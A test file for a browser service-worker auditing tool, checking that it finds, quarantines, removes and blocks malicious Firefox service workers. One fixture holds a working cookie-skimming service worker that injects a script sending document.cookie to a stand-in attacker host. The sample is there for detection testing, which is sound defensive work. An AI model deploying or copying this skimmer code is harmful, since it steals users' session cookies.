import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { DatabaseSync } from "node:sqlite";
import zlib from "node:zlib";
import { afterEach, describe, expect, it } from "vitest";
import {
  computeMorgueBucket,
  crc32c,
  decompressSnappyFramed,
  maskSnappyCrc32c,
  originToGeckoStorageDirName,
  ServiceWorkerAuditor
} from "../../src/index.js";
import { encodeSnappyFramed } from "./snappy-fixture-helper.js";

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await fs.rm(dir, { recursive: true, force: true }).catch(() => {});
  }
});

async function writeFirefoxOriginCache(params: {
  profileDir: string;
  origin: string;
  cacheName: string;
  scriptUrl: string;
  bodyUuid: string;
  scriptCode: string;
  gzip?: boolean;
}): Promise<string> {
  const originDirName = originToGeckoStorageDirName(params.origin);
  const cacheDir = path.join(params.profileDir, "storage", "default", originDirName, "cache");
  const bucket = computeMorgueBucket(params.bodyUuid);
  const morgueBucketDir = path.join(cacheDir, "morgue", bucket);
  await fs.mkdir(morgueBucketDir, { recursive: true });

  const sqlitePath = path.join(cacheDir, "caches.sqlite");
  const db = new DatabaseSync(sqlitePath);
  // Match real Mozilla Gecko dom/cache/DBSchema.cpp:
  //   caches (id INTEGER PRIMARY KEY AUTOINCREMENT)
  //   storage (namespace INTEGER NOT NULL, key BLOB NULL, cache_id INTEGER NOT NULL)
  // where `key` is bound as a UTF-16LE BLOB (`BindStringAsBlobByName`).
  db.exec(`
    CREATE TABLE caches (id INTEGER NOT NULL PRIMARY KEY AUTOINCREMENT);
    CREATE TABLE storage (namespace INTEGER NOT NULL, key BLOB NULL, cache_id INTEGER NOT NULL);
    CREATE TABLE entries (
      id INTEGER PRIMARY KEY,
      cache_id INTEGER,
      request_url_no_query TEXT,
      request_url_query TEXT,
      response_body_id TEXT
    );
    CREATE TABLE response_headers (entry_id INTEGER, name TEXT, value TEXT);
  `);
  db.prepare("INSERT INTO caches (id) VALUES (1)").run();
  db.prepare("INSERT INTO storage (namespace, key, cache_id) VALUES (1, ?, 1)").run(
    Buffer.from(params.cacheName, "utf16le")
  );
  db.prepare(
    "INSERT INTO entries (id, cache_id, request_url_no_query, request_url_query, response_body_id) VALUES (1, 1, ?, '', ?)"
  ).run(params.scriptUrl, params.bodyUuid);
  db.prepare(
    "INSERT INTO response_headers (entry_id, name, value) VALUES (1, 'Content-Type', 'application/javascript')"
  ).run();
  if (params.gzip) {
    db.prepare(
      "INSERT INTO response_headers (entry_id, name, value) VALUES (1, 'Content-Encoding', 'gzip')"
    ).run();
  }
  db.close();

  const payload = params.gzip
    ? zlib.gzipSync(Buffer.from(params.scriptCode, "utf8"))
    : Buffer.from(params.scriptCode, "utf8");
  const snappyBuf = encodeSnappyFramed(payload);
  const morgueFile = path.join(morgueBucketDir, `{${params.bodyUuid}}.final`);
  await fs.writeFile(morgueFile, snappyBuf);

  return morgueFile;
}

async function createFirefoxFixture() {
  const root = await makeTempDir("sw-firefox-fixture-");
  const userDataDir = path.join(root, "firefox");
  const profileDir = path.join(userDataDir, "abcd1234.default-release");
  const quarantineDir = path.join(root, "quarantine");
  const blocklistPath = path.join(root, "blocklist.json");

  await fs.mkdir(profileDir, { recursive: true });

  await fs.writeFile(
    path.join(userDataDir, "profiles.ini"),
    `[Profile0]\nName=default-release\nIsRelative=1\nPath=abcd1234.default-release\nDefault=1\n`
  );
  await fs.writeFile(path.join(profileDir, "prefs.js"), "// firefox prefs\n");

  // Create permissions.sqlite with standard Firefox moz_perms table
  const permsDb = new DatabaseSync(path.join(profileDir, "permissions.sqlite"));
  permsDb.exec(`
    CREATE TABLE moz_perms (
      id INTEGER PRIMARY KEY,
      origin TEXT,
      type TEXT,
      permission INTEGER,
      expireType INTEGER,
      expireTime INTEGER,
      modificationTime INTEGER
    )
  `);
  permsDb.close();

  const safeCacheUuid = "{11111111-2222-3333-4444-555555555555}";
  const safeBodyUuid = "aaaa1111-bbbb-2222-cccc-3333333333aa";

  const badCacheUuid = "{66666666-7777-8888-9999-aaaaaaaaaaaa}";
  const badBodyUuid = "dddd4444-eeee-5555-ffff-6666666666ff";

  await fs.writeFile(
    path.join(profileDir, "serviceworker.txt"),
    `${[
      "11",
      "",
      "https://safe-pwa.example/",
      "https://safe-pwa.example/sw.js",
      "true",
      safeCacheUuid,
      "0",
      "1700000000000000",
      "#",
      "",
      "https://skimmer.example/",
      "https://skimmer.example/sw.js",
      "true",
      badCacheUuid,
      "0",
      "1700000000000000",
      "#"
    ].join("\n")}\n`
  );

  const safeMorgueFile = await writeFirefoxOriginCache({
    profileDir,
    origin: "https://safe-pwa.example",
    cacheName: safeCacheUuid,
    scriptUrl: "https://safe-pwa.example/sw.js",
    bodyUuid: safeBodyUuid,
    scriptCode: `self.addEventListener('activate', () => { console.log('ready'); });`
  });

  const badMorgueFile = await writeFirefoxOriginCache({
    profileDir,
    origin: "https://skimmer.example",
    cacheName: badCacheUuid,
    scriptUrl: "https://skimmer.example/sw.js",
    bodyUuid: badBodyUuid,
    gzip: true,
    scriptCode: `
      self.addEventListener('fetch', (event) => {
        event.respondWith(
          fetch(event.request).then(async (res) => {
            const html = await res.text();
            const injected = html.replace('</body>', '<script>fetch("https://drop.evil.tld/?c="+document.cookie)</script></body>');
            return new Response(injected, { headers: { 'Content-Type': 'text/html' } });
          })
        );
      });
    `
  });

  return {
    userDataDir,
    profileDir,
    quarantineDir,
    blocklistPath,
    safeMorgueFile,
    badMorgueFile
  };
}

describe("Gecko / Firefox Binary Fixture Round-Trip", () => {
  it("extracts serviceworker.txt + caches.sqlite + Snappy/gzip morgue, surgically deletes one worker, restores from Quarantine, and manages Tier-1 permissions.sqlite blocks", async () => {
    const fixture = await createFirefoxFixture();
    const auditor = new ServiceWorkerAuditor();

    // 1. Scan & extract
    const report = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "gecko", browserName: "Firefox Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });

    expect(report.profilesDiscovered).toHaveLength(1);
    expect(report.workers).toHaveLength(2);

    const skimmer = report.workers.find(
      (w) => w.registration.origin === "https://skimmer.example"
    )!;
    const safe = report.workers.find((w) => w.registration.origin === "https://safe-pwa.example")!;

    expect(skimmer).toBeDefined();
    expect(safe).toBeDefined();
    expect(skimmer.registration.scripts).toHaveLength(1);
    expect(skimmer.registration.scripts[0].rawCode).toContain("document.cookie");
    expect(["HIGH", "CRITICAL"]).toContain(skimmer.scan.threatLevel);
    expect(safe.scan.threatLevel).toBe("CLEAN");

    // 2. Surgically remove skimmer.example + apply Tier-1 block in permissions.sqlite
    const remRes = await auditor.removeWorker(
      skimmer,
      {
        force: true,
        blockAfterRemoval: true,
        quarantineBaseDir: fixture.quarantineDir,
        blocklistPath: fixture.blocklistPath
      },
      report.profilesDiscovered
    );
    expect(remRes.success).toBe(true);
    expect(remRes.blockedTier1).toBe(true);

    // Verify bad morgue file deleted, safe morgue file intact
    await expect(fs.access(fixture.badMorgueFile)).rejects.toThrow();
    await expect(fs.access(fixture.safeMorgueFile)).resolves.toBeUndefined();

    // Verify safe worker remains in serviceworker.txt
    const afterRemove = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "gecko", browserName: "Firefox Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });
    expect(afterRemove.workers).toHaveLength(1);
    expect(afterRemove.workers[0].registration.origin).toBe("https://safe-pwa.example");

    // Verify permissions.sqlite contains DENY (2) cookie rule for https://skimmer.example
    const permsDb = new DatabaseSync(path.join(fixture.profileDir, "permissions.sqlite"), {
      readOnly: true
    });
    const row = permsDb
      .prepare("SELECT permission FROM moz_perms WHERE origin = ? AND type = 'cookie'")
      .get("https://skimmer.example") as { permission: number } | undefined;
    permsDb.close();
    expect(row?.permission).toBe(2);

    // 3. Unblock origin and verify row deleted
    const unblock = await auditor.unblockOrigin(
      "https://skimmer.example",
      report.profilesDiscovered,
      { force: true, blocklistPath: fixture.blocklistPath }
    );
    expect(unblock[0].success).toBe(true);

    const permsDb2 = new DatabaseSync(path.join(fixture.profileDir, "permissions.sqlite"), {
      readOnly: true
    });
    const row2 = permsDb2
      .prepare("SELECT permission FROM moz_perms WHERE origin = ? AND type = 'cookie'")
      .get("https://skimmer.example");
    permsDb2.close();
    expect(row2).toBeUndefined();

    // 4. Restore from Quarantine and confirm both workers return
    const restored = await auditor.restoreQuarantine(remRes.quarantineId!, {
      baseDir: fixture.quarantineDir,
      force: true
    });
    expect(restored.success).toBe(true);

    const afterRestore = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "gecko", browserName: "Firefox Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });
    expect(afterRestore.workers).toHaveLength(2);
  });

  it("decompresses real Mozilla Gecko Snappy Framed Streams using Gecko's un-inverted CRC-32C quirk", () => {
    const js = Buffer.from(
      "self.addEventListener('fetch', (e) => e.respondWith(fetch(e.request)));".repeat(20),
      "utf8"
    );
    // Start with standard RFC framed stream, then replace chunk checksum with Mozilla's un-inverted CRC-32C
    const framed = Buffer.from(encodeSnappyFramed(js));
    // Standard RFC checksum starts at offset 14 (10-byte identifier + 4-byte chunk header)
    const mozillaUninvertedCrc = ~crc32c(js) >>> 0;
    framed.writeUInt32LE(maskSnappyCrc32c(mozillaUninvertedCrc), 14);

    const out = decompressSnappyFramed(framed);
    expect(out.toString("utf8")).toBe(js.toString("utf8"));
  });
});
